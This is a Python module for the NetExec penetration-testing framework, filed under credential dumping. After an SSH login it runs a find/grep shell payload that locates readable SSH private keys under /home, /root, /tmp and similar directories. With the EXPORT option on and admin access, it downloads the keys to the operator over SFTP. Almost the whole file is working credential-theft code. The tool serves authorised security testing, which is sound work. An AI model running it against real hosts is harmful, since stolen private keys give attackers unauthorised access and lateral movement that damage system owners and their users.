from os import makedirs
from os.path import basename, join
from pathlib import Path

from nxc.helpers.misc import CATEGORY
from nxc.helpers.path import sanitize_path_component
from nxc.paths import NXC_PATH


class NXCModule:
    """
    Discover SSH private keys on Linux hosts over SSH (counterpart to SMB putty module).

    Module by meisterlos
    """

    name = "ssh-private-keys"
    description = "Search for SSH private keys under common paths on Linux."
    supported_protocols = ["ssh"]
    category = CATEGORY.CREDENTIAL_DUMPING

    def __init__(self):
        self.search_path = "/home /root /tmp /opt /var/tmp"
        self.export = False
        self.key_paths = []

    def options(self, context, module_options):
        r"""
        SEARCH_PATH    Space-separated roots to search (passed to find)
                       Default: "/home /root /tmp /opt /var/tmp"
        EXPORT         Download found keys via SFTP when running as on_admin_login (default: false)
        """
        if "SEARCH_PATH" in module_options:
            self.search_path = module_options["SEARCH_PATH"]
        if "EXPORT" in module_options:
            self.export = str(module_options["EXPORT"]).lower() in ("1", "true", "yes")

    def find_key_paths(self, connection):
        names = (
            "-name id_rsa -o -name id_ed25519 -o -name id_ecdsa -o -name id_dsa "
            "-o -name 'id_rsa]*' -o -name '*.pem' -o -name '*.key'"
        )
        payload = (
            f"find {self.search_path} -type f \\( {names} \\) ! -name '*.pub' "
            "-readable 2>/dev/null | while IFS= read -r f; do "
            'head -n1 "$f" 2>/dev/null | grep -q \'BEGIN \' && echo "$f"; done'
        )
        output = connection.execute(f'/bin/bash -c "{payload}"')
        if not output:
            return []
        return [line.rstrip() for line in output.splitlines() if line.strip()]

    def on_login(self, context, connection):
        if getattr(connection, "server_os_platform", "") != "Linux":
            context.log.display("Target is not Linux; skipping ssh-private-keys")
            return

        self.key_paths = self.find_key_paths(connection)
        if not self.key_paths:
            context.log.fail("No readable SSH private keys found")
            return

        context.log.success("SSH private key files:")
        for path in self.key_paths:
            context.log.highlight(path)
        if self.export:
            context.log.display(
                "EXPORT is set; keys will be downloaded when admin/root (on_admin_login)"
            )

    def on_admin_login(self, context, connection):
        if not self.export:
            return
        if getattr(connection, "server_os_platform", "") != "Linux":
            return

        paths = self.key_paths or self.find_key_paths(connection)
        if not paths:
            context.log.fail("No keys to export")
            return

        export_dir = join(NXC_PATH, "modules", "ssh-private-keys")
        makedirs(export_dir, exist_ok=True)
        sftp = connection.conn.open_sftp()

        for remote_path in paths:
            safe_name = sanitize_path_component(
                f"{connection.host}_{basename(remote_path)}"
            )
            local_path = Path(export_dir, safe_name).resolve()
            if Path(export_dir).resolve() not in local_path.parents:
                context.log.fail(f"Path traversal detected in {safe_name!r}, skipping")
                continue
            try:
                sftp.get(remote_path, str(local_path))
                context.log.success(f"Downloaded {remote_path} -> {local_path}")
            except Exception as e:
                context.log.fail(f"Failed to download {remote_path}: {e}")

        sftp.close()
